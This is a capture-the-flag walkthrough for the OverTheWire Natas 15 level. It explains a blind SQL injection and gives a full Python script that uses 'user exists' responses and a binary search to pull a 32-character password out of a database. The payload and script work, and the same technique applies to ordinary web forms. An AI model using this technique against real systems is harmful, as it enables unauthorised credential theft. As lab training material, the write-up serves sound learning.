# Natas 15 → Level 16

## Level Task
Find the Natas 16 password. The UI only reports whether a submitted username exists in the database, with no visible error for a wrong password.

## My Understanding
This is a blind SQL injection scenario. The application leaks one bit of information per request — whether the user exists — but nothing else. By injecting a boolean condition into the username field (e.g., checking individual characters of the stored password), we can deduce the password one character at a time using the "user exists" / "user doesn't exist" responses as a true/false oracle. A binary search per character makes this efficient.

## Solution
```python
import requests

url = "http://natas15.natas.labs.overthewire.org/index.php"
auth = ("natas15", "[CURRENT-LEVEL_PASSWORD]")
charset = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"
min_ord = min(ord(c) for c in charset)
max_ord = max(ord(c) for c in charset)

password = ""

with requests.Session() as session:
    for pos in range(1, 33):
        low, high = min_ord, max_ord
        while low < high:
            mid = (low + high) // 2
            payload = f'natas16" AND ORD(SUBSTRING(password, {pos}, 1)) > {mid} -- '
            resp = session.post(url, data={"username": payload}, auth=auth)

            if "This user exists." in resp.text:
                low = mid + 1
            else:
                high = mid

        password += chr(low)
        print(f"Position {pos:2d}: {chr(low)} | Current: {password}")

print("Final password:", password)
```

## Command Breakdown
- `import requests` — loads the HTTP client library used to talk to the challenge server.
- `url = "..."` — the endpoint being attacked.
- `auth = (...)` — HTTP Basic Auth credentials for the current level, needed to access the page at all.
- `charset = "..."` — the set of characters the password could be made of.
- `min_ord`/`max_ord` — the numeric (ASCII) bounds of that charset, used as binary-search boundaries.
- `password = ""` — accumulator for the recovered password.
- `with requests.Session() as session:` — opens a persistent HTTP session for all requests.
- `for pos in range(1, 33):` — loops over each of the 32 character positions in the password.
- `low, high = min_ord, max_ord` — resets binary search bounds for this character position.
- `while low < high:` — binary search loop that narrows down the character's ASCII value.
- `mid = (low + high) // 2` — picks the midpoint ASCII value to test.
- `payload = f'...'` — builds a SQL injection payload asking "is the ASCII value of this character greater than `mid`?"
- `resp = session.post(...)` — sends the payload as the username field.
- `if "This user exists." in resp.text:` — interprets the true/false oracle response.
- `low = mid + 1` / `high = mid` — adjusts the binary search range based on the oracle's answer.
- `password += chr(low)` — once the loop converges, appends the discovered character.
- `print(...)` — logs progress per character for visibility.
- `print("Final password:", password)` — outputs the fully recovered password.

## Key Takeaways
- Even a minimal "yes/no" response can be exploited as a full data-exfiltration oracle via blind SQL injection.
- Binary search dramatically reduces the number of requests needed per character compared to a linear guess.
- Any observable difference in application behavior (even just existence checks) can leak sensitive data if conditions can be injected.